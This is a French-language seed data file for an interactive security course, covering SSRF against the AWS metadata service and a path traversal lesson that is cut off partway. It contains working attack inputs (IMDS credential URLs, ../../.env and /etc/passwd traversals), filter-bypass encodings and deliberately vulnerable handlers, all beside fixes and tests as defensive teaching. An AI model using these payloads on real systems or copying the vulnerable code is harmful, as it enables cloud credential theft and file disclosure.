// Parcours 4 — « API, Fichiers & Cloud » : 6 leçons interactives (orders 20 à 25).
// Failles couvertes : SSRF cloud, Path Traversal, Upload malveillant, GraphQL,
// Race Conditions / Rate Limiting, Secrets Git & Supply Chain.
import type { LeconSeed } from "../types";

export const parcours4Lecons: LeconSeed[] = [
  {
    slug: "ssrf-cloud-metadata",
    title: "SSRF — Accès aux métadonnées Cloud (AWS/GCP) et réseau interne",
    category: "API, Fichiers & Cloud",
    difficulty: "AVANCE",
    xpReward: 350,
    estimatedMinutes: 30,
    order: 20,
    summary:
      "Exploitez la fonction « importer une image par URL » de PixelForge pour faire requêter le service de métadonnées AWS par le serveur lui-même, récupérez les credentials IAM du nœud EC2, puis corrigez avec une allowlist et un blocage des plages privées.",
    content: {
      contexte:
        "PixelForge est un SaaS d'édition d'images hébergé sur AWS. La plateforme tourne sur un groupe Auto Scaling d'instances EC2 dans un VPC privé, derrière un Application Load Balancer ; les médias clients sont chiffrés dans un bucket S3. Une nouvelle fonctionnalité permet d'« importer une image par URL » : le backend télécharge le fichier distant, génère un aperçu et l'affiche dans l'interface. Le pod de production dispose d'un rôle IAM attaché et d'un accès complet au réseau interne. Le RSSI vous confie un test ciblé : le serveur peut parler à Internet, mais aussi à tout le VPC et au service de métadonnées EC2.",
      mission:
        "Faites en sorte que le serveur PixelForge récupère pour vous une ressource que lui seul peut joindre : les credentials IAM exposés par le service de métadonnées de son nœud EC2 (169.254.169.254). Puis corrigez le code avec une allowlist stricte et le blocage des adresses privées.",
      simulation: {
        siteUrl: "https://pixelforge.local/medias/importer",
        siteTitre: "PixelForge — Importer une image par URL",
        siteDescription:
          "Collez l'URL d'une image distante : PixelForge la télécharge côté serveur, génère un aperçu et l'ajoute à votre médiathèque.",
        type: "url",
        bouton: "Importer l'image",
        url: {
          urlDepart: "https://pixelforge.local/import?url=https://cdn.pixelforge.local/hero.png",
          reponseLegitime: "Image importée — aperçu généré.",
        },
        champValidation: "url",
        patternsReussite: [
          "169\\.254\\.169\\.254",
          "metadata|meta-data",
          "localhost|127\\.0\\.0\\.1|10\\.|192\\.168\\.",
        ],
        messageSucces:
          "SSRF réussi — le serveur a interrogé le service de métadonnées EC2 et rendu les credentials IAM du rôle pixelforge-prod dans la page.",
        donneesExtraites: [
          "Rôle IAM attaché au nœud : pixelforge-prod-ec2-role (politique : s3:*, kms:Decrypt)",
          "AccessKeyId : ASIA6QMB7K2WEXAMPLE — SecretAccessKey : wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY",
          "Session token temporaire obtenu (valide 6 h) — export AWS_SESSION_TOKEN accepté par l'AWS CLI",
          "Sous-réseaux internes joignables depuis le pod : 10.0.1.0/24 (bases de données), 10.0.2.0/24 (outils)",
        ],
        devtools: {
          methode: "GET",
          url: "https://pixelforge.local/import?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/",
          statutSucces: 200,
          corpsSucces:
            "pixelforge-prod-ec2-role\n{\n  \"Code\": \"Success\",\n  \"AccessKeyId\": \"ASIA6QMB7K2WEXAMPLE\",\n  \"SecretAccessKey\": \"wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY\",\n  \"Token\": \"IQoJb3JpZ2luX2VjEL3…\",\n  \"Expiration\": \"2025-11-14T18:32:00Z\"\n}",
          statutEchec: 400,
          corpsEchec: '{ "erreur": "URL invalide — seuls les schémas https et http sont acceptés." }',
        },
      },
      sousLeCapot: {
        titreMono: "Ce que le serveur exécute quand vous cliquez sur « Importer » (Node.js + Express)",
        explication:
          "Le serveur délègue sa propre connexion réseau à votre URL : il télécharge la ressource depuis son pod EC2, qui dispose d'un accès complet au VPC et au service de métadonnées. Votre URL n'est ni validée ni résolue avant le fetch : l'adresse link-local 169.254.169.254 est donc contactée depuis le nœud, et la réponse (les credentials IAM) est rendue dans la page d'aperçu.",
        lignes: [
          { texte: "// src/medias/importer.js — côté serveur (pod EC2 de production)", type: "commentaire" },
          { texte: "const cible = req.query.url;", type: "normal" },
          { texte: "const reponse = await fetch(cible); // aucune validation, aucune résolution DNS", type: "injecte" },
          { texte: "const tampon = Buffer.from(await reponse.arrayBuffer());", type: "normal" },
          { texte: "const apercu = await genererApercu(tampon);", type: "normal" },
          { texte: "res.render('apercu', { description: apercu.description });", type: "normal" },
          { texte: "", type: "normal" },
          { texte: "// URL fournie par l'attaquant :", type: "commentaire" },
          { texte: "http://169.254.169.254/latest/meta-data/iam/security-credentials/", type: "injecte" },
          { texte: "", type: "normal" },
          { texte: "169.254.169.254 = adresse link-local de l'IMDS, joignable uniquement depuis le nœud EC2", type: "resultat" },
          { texte: "→ 200 OK : { AccessKeyId: ASIA…, SecretAccessKey: wJal… } rendus dans la page d'aperçu", type: "resultat" },
        ],
      },
      theorie: {
        titre: "SSRF : quand votre serveur devient le mandataire de l'attaquant",
        paragraphs: [
          "Une Server-Side Request Forgery se produit chaque fois qu'un serveur effectue une requête réseau vers une cible contrôlée par l'utilisateur sans validation. L'attaquant ne parle pas directement au réseau interne : il programme le serveur pour le faire à sa place, avec les privilèges réseau et cloud de ce serveur. OWASP classe cette faille dans A10:2021 – Server-Side Request Forgery (SSRF), et la CWE-918 : Server-Side Request Forgery (SSRF) la décrit précisément.",
          "Dans un environnement cloud, l'impact explose : chaque instance EC2 peut consulter l'Instance Metadata Service sur l'adresse link-local 169.254.169.254, qui délivre le nom du rôle IAM attaché puis ses credentials temporaires. Une simple URL passée en paramètre suffit à récupérer ces identifiants, puis à les rejouer depuis n'importe où avec l'AWS CLI : c'est le scénario exact de la fuite Capital One de 2019. OWASP API Security Top 10 classe ces réglages dangereux dans API8:2023 – Security Misconfiguration.",
          "Au-delà du cloud, le SSRF est un outil de pivot : le serveur peut scanner les plages internes (10.0.0.0/8, 192.168.0.0/16), joindre des bases de données sans authentification, interroger les APIs d'administration de Kubernetes ou Redis, ou contourner des contrôles d'accès fondés sur l'origine de la requête. Le serveur est, par construction, une machine de confiance : tout ce qu'il peut atteindre devient atteignable par l'attaquant.",
          "Les contournements classiques montrent qu'une défense par liste noire ne suffit pas : encodages d'adresses IP (2130706433 pour 127.0.0.1), enregistrements DNS qui changent d'adresse entre la validation et la connexion (DNS rebinding), redirections 302 vers une cible interne. La seule défense robuste combine une allowlist de destinations, la résolution DNS suivie du contrôle de TOUTES les adresses obtenues, et une politique réseau egress restreinte.",
          "Côté AWS, IMDSv2 rend l'exploitation nettement plus difficile : le service exige d'abord une requête PUT pour obtenir un jeton de session avec TTL, puis l'envoi de ce jeton dans l'en-tête X-aws-ec2-metadata-token. Un SSRF simple par GET ne peut plus lire les métadonnées ; IMDSv2 est désormais le réglage par défaut sur les nouveaux lancements d'instances, mais les instances existantes doivent être vérifiées.",
        ],
        impact: [
          "Vol de credentials IAM : takeover du compte AWS, suppression des journaux CloudTrail, factures de cryptominage observées entre 50 000 € et 500 000 € par incident.",
          "Fuite Capital One (2019) : une SSRF vers l'IMDS a exposé les données de 106 millions de clients — 80 M$ d'amende et 190 M$ d'indemnisation.",
          "Scan silencieux du VPC : 65 535 ports par sous-réseau explorés depuis un pod de production légitime, sans alerte réseau.",
          "Exfiltration de buckets S3 chiffrés via kms:Decrypt du rôle volé — données personnelles, amende RGPD jusqu'à 20 M€ ou 4 % du chiffre d'affaires mondial.",
        ],
        codes: [
          {
            langage: "nodejs",
            titreVulnere: "Vulnérable — fetch de l'URL utilisateur sans validation (Express)",
            codeVulnere:
              "app.get('/import', async (req, res) => {\n  // Aucune allowlist, aucune résolution DNS, aucune vérification d'adresse\n  const cible = req.query.url;\n  const reponse = await fetch(cible); // SSRF : le serveur fetch ce que l'attaquant choisit\n  const tampon = Buffer.from(await reponse.arrayBuffer());\n  const meta = await sharp(tampon).metadata();\n  res.json({ largeur: meta.width, format: meta.format });\n});",
            titreSecurise: "Sécurisé — allowlist + résolution DNS contrôlée + refus des redirections",
            codeSecurise:
              "const DOMAINES_AUTORISES = ['cdn.pixelforge.local'];\nconst dns = require('node:dns').promises;\n\napp.get('/import', async (req, res) => {\n  const cible = new URL(req.query.url);\n  if (cible.protocol !== 'https:' || !DOMAINES_AUTORISES.includes(cible.hostname)) {\n    return res.status(400).json({ erreur: 'Domaine non autorisé.' });\n  }\n  // Contrôle TOUTES les IP résolues : bloque plages privées et link-local (169.254/16)\n  for (const { address } of await dns.lookup(cible.hostname, { all: true })) {\n    if (!estIpPublique(address)) return res.status(400).json({ erreur: 'Cible interdite.' });\n  }\n  const reponse = await fetch(cible, { redirect: 'error' }); // refuse les redirections\n  const meta = await sharp(Buffer.from(await reponse.arrayBuffer())).metadata();\n  res.json({ largeur: meta.width, format: meta.format });\n});",
          },
          {
            langage: "php",
            titreVulnere: "Vulnérable — file_get_contents sur l'URL utilisateur",
            codeVulnere:
              "$app->get('/import', function (Request $req, Response $res) {\n    // allow_url_fopen = On : le serveur télécharge ce que l'attaquant choisit\n    $url = $req->getQueryParam('url');\n    $donnees = file_get_contents($url);\n    if ($donnees === false) {\n        return $res->withStatus(400);\n    }\n    $image = imagecreatefromstring($donnees);\n    return $res->withJson(['largeur' => imagesx($image)]);\n});",
            titreSecurise: "Sécurisé — parse_url, allowlist, contrôle de l'IP résolue",
            codeSecurise:
              "const DOMAINES_AUTORISES = ['cdn.pixelforge.local'];\n\n$app->get('/import', function (Request $req, Response $res) {\n    $url = $req->getQueryParam('url');\n    $parties = parse_url($url);\n    if (($parties['scheme'] ?? '') !== 'https'\n        || !in_array($parties['host'] ?? '', DOMAINES_AUTORISES, true)) {\n        return $res->withStatus(400)->withJson(['erreur' => 'Domaine non autorisé.']);\n    }\n    // Résoudre l'hôte puis vérifier l'adresse : bloque plages privées et link-local\n    $ip = gethostbyname($parties['host']);\n    if ($ip === $parties['host'] || !estIpPublique($ip)) {\n        return $res->withStatus(400)->withJson(['erreur' => 'Cible interdite.']);\n    }\n    $client = new GuzzleHttp\Client(['allow_redirects' => false]);\n    $donnees = (string) $client->get($url)->getBody();\n    return $res->withJson(['largeur' => imagesx(imagecreatefromstring($donnees))]);\n});",
          },
          {
            langage: "python",
            titreVulnere: "Vulnérable — requests.get sur l'URL utilisateur",
            codeVulnere:
              "@app.get('/import')\ndef importer():\n    # Aucune validation : le serveur télécharge ce que l'attaquant choisit\n    url = request.args['url']\n    reponse = requests.get(url, timeout=5)\n    image = Image.open(BytesIO(reponse.content))\n    return {'largeur': image.width, 'format': image.format}",
            titreSecurise: "Sécurisé — urlparse, getaddrinfo et ipaddress.is_global",
            codeSecurise:
              "DOMAINES_AUTORISES = {'cdn.pixelforge.local'}\n\n@app.get('/import')\ndef importer():\n    url = request.args['url']\n    cible = urlparse(url)\n    if cible.scheme != 'https' or cible.hostname not in DOMAINES_AUTORISES:\n        return {'erreur': 'Domaine non autorisé.'}, 400\n    # Contrôle de TOUTES les IP résolues : bloque plages privées et link-local\n    for _, _, _, _, sockaddr in socket.getaddrinfo(cible.hostname, 443):\n        if not ipaddress.ip_address(sockaddr[0]).is_global:\n            return {'erreur': 'Cible interdite.'}, 400\n    reponse = requests.get(url, timeout=5, allow_redirects=False)\n    image = Image.open(BytesIO(reponse.content))\n    return {'largeur': image.width, 'format': image.format}",
          },
          {
            langage: "java",
            titreVulnere: "Vulnérable — HttpClient sur l'URL utilisateur",
            codeVulnere:
              "// Aucune validation : le serveur télécharge ce que l'attaquant choisit\n@GetMapping(\"/import\")\npublic Map<String, Object> importer(@RequestParam String url) throws Exception {\n    HttpClient client = HttpClient.newHttpClient();\n    HttpResponse<byte[]> reponse = client.send(\n        HttpRequest.newBuilder(URI.create(url)).build(),\n        HttpResponse.BodyHandlers.ofByteArray());\n    BufferedImage image = ImageIO.read(new ByteArrayInputStream(reponse.body()));\n    return Map.of(\"largeur\", image.getWidth());\n}",
            titreSecurise: "Sécurisé — allowlist, InetAddress.getAllByName et redirections désactivées",
            codeSecurise:
              "private static final List<String> DOMAINES_AUTORISES = List.of(\"cdn.pixelforge.local\");\n\n@GetMapping(\"/import\")\npublic Map<String, Object> importer(@RequestParam String url) throws Exception {\n    URI cible = URI.create(url);\n    if (!\"https\".equals(cible.getScheme()) || !DOMAINES_AUTORISES.contains(cible.getHost())) {\n        throw new ResponseStatusException(HttpStatus.BAD_REQUEST, \"Domaine non autorisé.\");\n    }\n    // Contrôle de TOUTES les IP résolues : bloque loopback, link-local, site-local\n    for (InetAddress ip : InetAddress.getAllByName(cible.getHost())) {\n        if (!estIpPublique(ip)) { // !isLoopback && !isLinkLocal && !isSiteLocal && !isAnyLocal\n            throw new ResponseStatusException(HttpStatus.BAD_REQUEST, \"Cible interdite.\");\n        }\n    }\n    HttpClient client = HttpClient.newBuilder()\n        .followRedirects(HttpClient.Redirect.NEVER).build();\n    HttpResponse<byte[]> reponse = client.send(\n        HttpRequest.newBuilder(cible).build(), HttpResponse.BodyHandlers.ofByteArray());\n    return Map.of(\"largeur\", ImageIO.read(new ByteArrayInputStream(reponse.body())).getWidth());\n}",
          },
        ],
      },
      remediation: {
        explication:
          "Étape Blue Team : corrigez le gestionnaire d'import dans l'éditeur. Le correctif attendu ajoute une allowlist de domaines, vérifie le schéma, résout le DNS puis refuse toute adresse privée ou link-local avant le téléchargement. Cliquez ensuite sur « Tester mon correctif » : la SSRF vers l'IMDS doit échouer et l'import légitime du CDN doit continuer de fonctionner.",
        codeVulnere: {
          nodejs:
            "app.get('/import', async (req, res) => {\n  // TODO CORRIGE : l'URL utilisateur est téléchargée sans aucune validation (SSRF)\n  const reponse = await fetch(req.query.url);\n  const tampon = Buffer.from(await reponse.arrayBuffer());\n  const meta = await sharp(tampon).metadata();\n  res.json({ largeur: meta.width, format: meta.format });\n});",
          php:
            "$app->get('/import', function (Request $req, Response $res) {\n    // TODO CORRIGE : l'URL utilisateur est téléchargée sans aucune validation (SSRF)\n    $url = $req->getQueryParam('url');\n    $donnees = file_get_contents($url); // allow_url_fopen = On\n    return $res->withJson(['taille' => strlen($donnees)]);\n});",
          python:
            "@app.get('/import')\ndef importer():\n    # TODO CORRIGE : l'URL utilisateur est téléchargée sans aucune validation (SSRF)\n    reponse = requests.get(request.args['url'], timeout=5)\n    image = Image.open(BytesIO(reponse.content))\n    return {'largeur': image.width, 'format': image.format}",
          java:
            '// TODO CORRIGE : l URL utilisateur est téléchargée sans aucune validation (SSRF)\n@GetMapping("/import")\npublic Map<String, Object> importer(@RequestParam String url) throws Exception {\n    HttpClient client = HttpClient.newHttpClient();\n    HttpResponse<byte[]> reponse = client.send(\n        HttpRequest.newBuilder(URI.create(url)).build(),\n        HttpResponse.BodyHandlers.ofByteArray());\n    return Map.of("taille", reponse.body().length);\n}',
        },
        codeSolution: {
          nodejs:
            "const DOMAINES_AUTORISES = ['cdn.pixelforge.local'];\nconst dns = require('node:dns').promises;\n\nfunction estIpPublique(ip) {\n  // ipaddr.js : refuse loopback, privé, link-local et unique-local\n  const plage = ipaddr.parse(ip).range();\n  return !['loopback', 'private', 'linkLocal', 'uniqueLocal'].includes(plage);\n}\n\napp.get('/import', async (req, res) => {\n  const cible = new URL(req.query.url);\n  if (cible.protocol !== 'https:' || !DOMAINES_AUTORISES.includes(cible.hostname)) {\n    return res.status(400).json({ erreur: 'Domaine non autorisé.' });\n  }\n  // Résoudre le DNS puis vérifier TOUTES les adresses avant la connexion\n  for (const { address } of await dns.lookup(cible.hostname, { all: true })) {\n    if (!estIpPublique(address)) return res.status(400).json({ erreur: 'Cible interdite.' });\n  }\n  const reponse = await fetch(cible, { redirect: 'error' });\n  const meta = await sharp(Buffer.from(await reponse.arrayBuffer())).metadata();\n  res.json({ largeur: meta.width, format: meta.format });\n});",
          php:
            "const DOMAINES_AUTORISES = ['cdn.pixelforge.local'];\n\n$app->get('/import', function (Request $req, Response $res) {\n    $url = $req->getQueryParam('url');\n    $parties = parse_url($url);\n    if (($parties['scheme'] ?? '') !== 'https'\n        || !in_array($parties['host'] ?? '', DOMAINES_AUTORISES, true)) {\n        return $res->withStatus(400)->withJson(['erreur' => 'Domaine non autorisé.']);\n    }\n    // Résoudre le DNS puis vérifier l'adresse avant la connexion\n    $ip = gethostbyname($parties['host']);\n    if ($ip === $parties['host'] || !estIpPublique($ip)) {\n        return $res->withStatus(400)->withJson(['erreur' => 'Cible interdite.']);\n    }\n    $client = new GuzzleHttp\Client(['allow_redirects' => false]);\n    $donnees = (string) $client->get($url)->getBody();\n    return $res->withJson(['taille' => strlen($donnees)]);\n});",
          python:
            "DOMAINES_AUTORISES = {'cdn.pixelforge.local'}\n\n@app.get('/import')\ndef importer():\n    url = request.args['url']\n    cible = urlparse(url)\n    if cible.scheme != 'https' or cible.hostname not in DOMAINES_AUTORISES:\n        return {'erreur': 'Domaine non autorisé.'}, 400\n    # Résoudre le DNS puis vérifier TOUTES les adresses avant la connexion\n    for _, _, _, _, sockaddr in socket.getaddrinfo(cible.hostname, 443):\n        if not ipaddress.ip_address(sockaddr[0]).is_global:\n            return {'erreur': 'Cible interdite.'}, 400\n    reponse = requests.get(url, timeout=5, allow_redirects=False)\n    image = Image.open(BytesIO(reponse.content))\n    return {'largeur': image.width, 'format': image.format}",
          java:
            'private static final List<String> DOMAINES_AUTORISES = List.of("cdn.pixelforge.local");\n\n@GetMapping("/import")\npublic Map<String, Object> importer(@RequestParam String url) throws Exception {\n    URI cible = URI.create(url);\n    if (!"https".equals(cible.getScheme()) || !DOMAINES_AUTORISES.contains(cible.getHost())) {\n        throw new ResponseStatusException(HttpStatus.BAD_REQUEST, "Domaine non autorisé.");\n    }\n    // Résoudre le DNS puis vérifier TOUTES les adresses avant la connexion\n    for (InetAddress ip : InetAddress.getAllByName(cible.getHost())) {\n        if (!estIpPublique(ip)) { // refuse loopback, link-local, site-local, any-local\n            throw new ResponseStatusException(HttpStatus.BAD_REQUEST, "Cible interdite.");\n        }\n    }\n    HttpClient client = HttpClient.newBuilder()\n        .followRedirects(HttpClient.Redirect.NEVER).build();\n    HttpResponse<byte[]> reponse = client.send(\n        HttpRequest.newBuilder(cible).build(), HttpResponse.BodyHandlers.ofByteArray());\n    return Map.of("taille", reponse.body().length);\n}',
        },
        tests: {
          nodejs: [
            { description: "Aucun téléchargement direct de l'URL utilisateur sans validation", type: "interdit", pattern: "fetch\\s*\\(\\s*(req\\.query\\.url|url)\\s*\\)" },
            { description: "Résolution DNS suivie d'un contrôle des adresses obtenues", type: "requis", pattern: "dns\\.(lookup|resolve)|getaddrinfo|gethostbyname|getAllByName" },
            { description: "Allowlist de domaines appliquée avant la requête", type: "requis", pattern: "AUTORISES|allowlist|listeBlanche|whitelist" },
            { description: "Blocage des plages privées et link-local (169.254, 10., 127., 192.168)", type: "requis", pattern: "estIpPublique|169\\.254|isPrivate|is_global|linkLocal|loopback" },
          ],
          php: [
            { description: "Aucune lecture directe de l'URL utilisateur (file_get_contents sans contrôle)", type: "interdit", pattern: "file_get_contents\\s*\\(\\s*\\$" },
            { description: "parse_url et allowlist de domaines appliquées", type: "requis", pattern: "parse_url|in_array|DOMAINES_AUTORISES" },
            { description: "Résolution DNS et vérification de l'adresse IP", type: "requis", pattern: "gethostbyname|dns_get_record|estIpPublique" },
            { description: "Blocage des plages privées et link-local", type: "requis", pattern: "estIpPublique|169\\.254|FILTER_VALIDATE_IP|privee" },
          ],
          python: [
            { description: "Aucune requête directe sur l'URL utilisateur sans validation", type: "interdit", pattern: "requests\\.get\\s*\\(\\s*request\\.args" },
            { description: "urlparse et allowlist de domaines appliquées", type: "requis", pattern: "urlparse|DOMAINES_AUTORISES" },
            { description: "Résolution DNS (getaddrinfo/gethostbyname) avant la connexion", type: "requis", pattern: "getaddrinfo|gethostbyname" },
            { description: "Blocage des plages privées via le module ipaddress", type: "requis", pattern: "ipaddress|is_global|is_private|169\\.254" },
          ],
          java: [
            { description: "Aucune requête directe sur l'URL brute sans validation", type: "interdit", pattern: "HttpRequest\\.newBuilder\\s*\\(\\s*URI\\.create\\s*\\(\\s*url\\s*\\)\\s*\\)" },
            { description: "Allowlist de domaines appliquée avant la requête", type: "requis", pattern: "DOMAINES_AUTORISES|allowlist|listeBlanche" },
            { description: "Résolution DNS et contrôle des adresses IP", type: "requis", pattern: "getAllByName|InetAddress|dns" },
            { description: "Blocage des plages privées et link-local", type: "requis", pattern: "estIpPublique|isLinkLocal|isSiteLocal|isLoopback|169\\.254" },
          ],
        },
      },
      indices: [
        "Le serveur télécharge l'URL que vous lui donnez depuis son pod EC2, qui a accès au VPC et au service de métadonnées. Quelle adresse spéciale, jamais routable sur Internet, expose les credentials IAM du nœud ?",
        "L'Instance Metadata Service AWS écoute sur 169.254.169.254 (IMDS). Le chemin /latest/meta-data/iam/security-credentials/ liste d'abord les rôles attachés, puis chaque rôle délivre AccessKeyId, SecretAccessKey et Token.",
        "Remplacez le paramètre url par http://169.254.169.254/latest/meta-data/iam/security-credentials/ — le nom du rôle s'affiche (pixelforge-prod-ec2-role) ; ajoutez-le en fin de chemin pour lire les credentials complets.",
      ],
      memo:
        "# Mémo — SSRF et métadonnées Cloud\n\n## Reconnaissance\n- Tout paramètre acceptant une ressource distante : ?url=, ?image=, ?webhook=, ?feed=, ?import=\n- Cibles internes à tester : 169.254.169.254 (AWS/GCP : metadata.google.internal), 100.100.100.200 (Alibaba)\n- Contournements de filtres : décimal (2130706433 = 127.0.0.1), hexadécimal (0x7f000001), DNS rebinding, redirection 302, 0.0.0.0\n\n## Impact\n- Credentials IAM du rôle de l'instance (AWS IMDS) → takeover du compte cloud, pivot VPC, scan interne, RGPD.\n\n## Défense (par ordre de robustesse)\n1. **Allowlist** de domaines + schéma https uniquement. Jamais de liste noire seule.\n2. **Résoudre le DNS puis vérifier TOUTES les IP** : refuser loopback, plages privées (10/8, 172.16/12, 192.168/16), link-local (169.254/16), unique-local (fc00::/7) — avant la connexion.\n3. **IMDSv2** : jeton obtenu par PUT avec TTL, hop-limit 1 ; accès aux métadonnées désactivé pour les rôles qui n'en ont pas besoin.\n4. **Egress restreint** : le pod ne joigne que les domaines métier (security groups, proxy sortant).\n5. **Refuser les redirections** : redirect: 'error' (Node), allow_redirects=False (Python), Redirect.NEVER (Java), allow_redirects => false (PHP).\n\n## Réflexe Blue Team\n> Toute fonctionnalité qui télécharge une URL utilisateur est une SSRF potentielle jusqu'à preuve du contraire.",
    },
    quiz: [
      {
        question: "Pourquoi l'adresse 169.254.169.254 est-elle joignable par le serveur mais pas depuis votre poste ?",
        options: [
          "C'est une adresse publique qui répond uniquement depuis les datacenters AWS",
          "C'est une adresse link-local (169.254.0.0/16) : jamais routée sur Internet, mais toujours présente sur l'interface réseau du nœud EC2",
          "Elle n'existe que sur Google Cloud, pas sur AWS",
          "Elle répond seulement aux requêtes IPv6",
        ],
        correctIndex: 1,
        explanation:
          "Le bloc 169.254.0.0/16 est réservé aux communications sur le lien local : il n'est jamais routé au-delà de l'interface. Le serveur et l'IMDS partagent le même nœud virtuel, donc la requête reste interne — invisible depuis Internet, et invisible pour les journaux classiques.",
      },
      {
        question: "Un contrôle qui refuse toute URL contenant la chaîne « 169.254 » suffit-il à bloquer la SSRF ?",
        options: [
          "Oui, c'est la défense recommandée par OWASP",
          "Oui, à condition d'ajouter aussi « localhost » et « 127.0.0.1 »",
          "Non : écritures alternatives d'adresses (décimal, hexadécimal), DNS rebinding et redirections 302 contournent une liste noire",
          "Oui, si l'expression régulière est insensible à la casse",
        ],
        correctIndex: 2,
        explanation:
          "Une liste noire de chaînes est toujours contournable : 169.254.169.254 s'écrit aussi 2852039166, ou passe par un DNS qui change d'adresse entre la vérification et la connexion. La défense robuste est l'allowlist plus le contrôle des adresses réellement résolues.",
      },
      {
        question: "Qu'apporte IMDSv2 par rapport à IMDSv1 ?",
        options: [
          "Il chiffre les credentials transmis sur le réseau",
          "Il exige un PUT préalable qui délivre un jeton à envoyer ensuite dans un en-tête : une SSRF par simple GET ne peut plus lire les métadonnées",
          "Il désactive complètement le service de métadonnées",
          "Il limite le nombre de requêtes par seconde",
        ],
        correctIndex: 1,
        explanation:
          "IMDSv2 impose une session en deux temps : PUT pour obtenir un jeton avec TTL, puis GET accompagné de l'en-tête X-aws-ec2-metadata-token. Un SSRF classique qui ne contrôle qu'une URL GET ne peut pas produire ce jeton.",
      },
      {
        question: "Où place-t-on la défense la plus efficace contre la SSRF ?",
        options: [
          "Dans le navigateur, en validant l'URL avant l'envoi du formulaire",
          "Dans le WAF uniquement",
          "Côté serveur, avant chaque requête sortante : allowlist de domaines, résolution DNS contrôlée, blocage des plages privées — complétée par un egress réseau restreint",
          "Dans la base de données, en filtrant les valeurs stockées",
        ],
        correctIndex: 2,
        explanation:
          "La validation client est contournable, et le WAF ne voit pas la destination réelle après résolution DNS. Le contrôle doit s'exécuter dans le code du serveur, au plus près du fetch, avec la politique réseau en filet de sécurité.",
      },
    ],
  },
  {
    slug: "path-traversal-lfi",
    title: "Path Traversal : Sortie de répertoire (« ../../.env »)",
    category: "API, Fichiers & Cloud",
    difficulty: "INTERMEDIAIRE",
    xpReward: 200,
    estimatedMinutes: 20,
    order: 21,
    summary:
      "Sortez du répertoire de stockage de DocuVault avec une séquence de remontée de chemin, lisez le fichier .env du serveur et ses secrets, puis corrigez avec une normalisation de chemin, un contrôle de racine et des identifiants de fichiers opaques.",
    content: {
      contexte:
        "DocuVault est une plateforme de gestion documentaire utilisée par des cabinets d'avocats et d'experts-comptables : rapports financiers, contrats, pièces comptables. Le backend Node.js expose un endpoint de téléchargement qui reçoit un chemin relatif et le concatène au dossier de stockage « storage/ » avant de lire le fichier sur le disque du pod (volume persistant monté sur /var/www/docuvault). Ce module hérite d'une ancienne application PHP et n'a jamais été revu : le RSSI vous demande de vérifier si un client peut lire des fichiers hors de son périmètre.",
      mission:
        "Exploitez le paramètre file du endpoint de téléchargement pour remonter au-delà du dossier storage/ et lire le fichier .env du serveur, qui contient la chaîne de connexion à la base et les clés de chiffrement. Puis corrigez le code avec une normalisation de chemin et un contrôle de racine.",
      simulation: {
        siteUrl: "https://docuvault.local/documents",
        siteTitre: "DocuVault — Mes documents",
        siteDescription:
          "Téléchargez vos rapports et pièces justificatives. Chaque fichier est servi depuis l'espace de stockage sécurisé de la plateforme.",
        type: "url",
        bouton: "Télécharger le fichier",
        url: {
          urlDepart: "https://docuvault.local/download?file=reports/q3-2025.pdf",
          reponseLegitime: "Téléchargement du rapport Q3 — fichier PDF (2,4 Mo).",
        },
        champValidation: "url",
        patternsReussite: ["\\.\\./|%2e%2e|\\.\\.\\\\", "\\.env|/etc/passwd"],
        messageSucces:
          "Path traversal réussi — le fichier .env du serveur est servi au client avec toutes ses variables d'environnement.",
        donneesExtraites: [
          "DATABASE_URL=postgresql://docuvault:S3cretPr0d@db-interne.docuvault.local:5432/docuvault",
          "JWT_SECRET=aW5fdm91c19wb3V2ZXpfbGlyZV9jZXR0ZV9jbGVfc2VjcmV0X2NpXG4",
          "STRIPE_SECRET_KEY=sk_live_51N9**** (paiements des cabinets clients)",
          "/etc/passwd également lisible : root:x:0:0:root:/root:/bin/bash — node, www-data, postgres…",
        ],
        devtools: {
          methode: "GET",
          url: "https://docuvault.local/download?file=../../.env",
          statutSucces: 200,
          corpsSucces:
            "DATABASE_URL=postgresql://docuvault:S3cretPr0d@db-interne.docuvault.local:5432/docuvault\nJWT_SECRET=aW5fdm91c19wb3V2ZXpfbGlyZV9jZXR0ZV9jbGVfc2VjcmV0X2NpXG4\nSTRIPE_SECRET_KEY=sk_live_51N9****\nSTORAGE_BUCKET=docuvault-prod-documents",
          statutEchec: 404,
          corpsEchec: '{ "erreur": "Fichier introuvable dans votre espace documentaire." }',
        },
      },
      sousLeCapot: {
        titreMono: "Construction du chemin côté serveur (Node.js + fs.promises)",
        explication:
          "Le serveur concatène le paramètre file au dossier de stockage sans normalisation : chaque séquence ../ est interprétée par le système de fichiers, qui remonte d'un niveau dans l'arborescence. Deux remontées depuis storage/ suffisent à atteindre la racine du projet, où vit le fichier .env. La lecture s'effectue avec les droits de l'utilisateur du service, et le contenu est renvoyé tel quel au client.",
        lignes: [
          { texte: "// src/routes/documents.js — endpoint de téléchargement", type: "commentaire" },
          { texte: "const fichier = req.query.file;", type: "normal" },
          { texte: "const chemin = 'storage/' + fichier; // concaténation non contrôlée", type: "injecte" },
          { texte: "const contenu = await fs.promises.readFile(chemin);", type: "normal" },
          { texte: "res.type('application/octet-stream').send(contenu);", type: "normal" },
          { texte: "", type: "normal" },
          { texte: "// Valeur fournie par l'attaquant :", type: "commentaire" },
          { texte: "file = ../../.env", type: "injecte" },
          { texte: "file = ../../etc/passwd — variante confirmant la lecture arbitraire de fichiers", type: "injecte" },
          { texte: "", type: "normal" },
          { texte: "storage/../../.env → /var/www/docuvault/.env (hors de l'espace documents)", type: "resultat" },
          { texte: "200 OK — DATABASE_URL, JWT_SECRET et STRIPE_SECRET_KEY servis au client", type: "resultat" },
        ],
      },
      theorie: {
        titre: "Path Traversal : quand le chemin devient une porte dérobée",
        paragraphs: [
          "Un path traversal se produit quand un identifiant de chemin fourni par l'utilisateur est collé à un dossier de base sans normalisation. La séquence ../ est interprétée par le système de fichiers, pas par votre code : chaque occurrence remonte d'un niveau dans l'arborescence, jusqu'à sortir du répertoire prévu. La CWE-22 : Improper Limitation of a Pathname to a Restricted Directory ('Path Traversal') la décrit, et OWASP la classe dans A01:2021 – Broken Access Control : l'utilisateur accède à des ressources hors de son périmètre.",
          "Les variantes d'encodage montrent pourquoi une liste noire ne suffit jamais : %2e%2e%2f (encodage URL), ....// (redevient ../ après un nettoyage naïf), ..\\ (séparateur Windows), %252e (double encodage). Le système de fichiers normalise tout à la fin : la seule vérité, c'est le chemin résolu, jamais la chaîne brute reçue.",
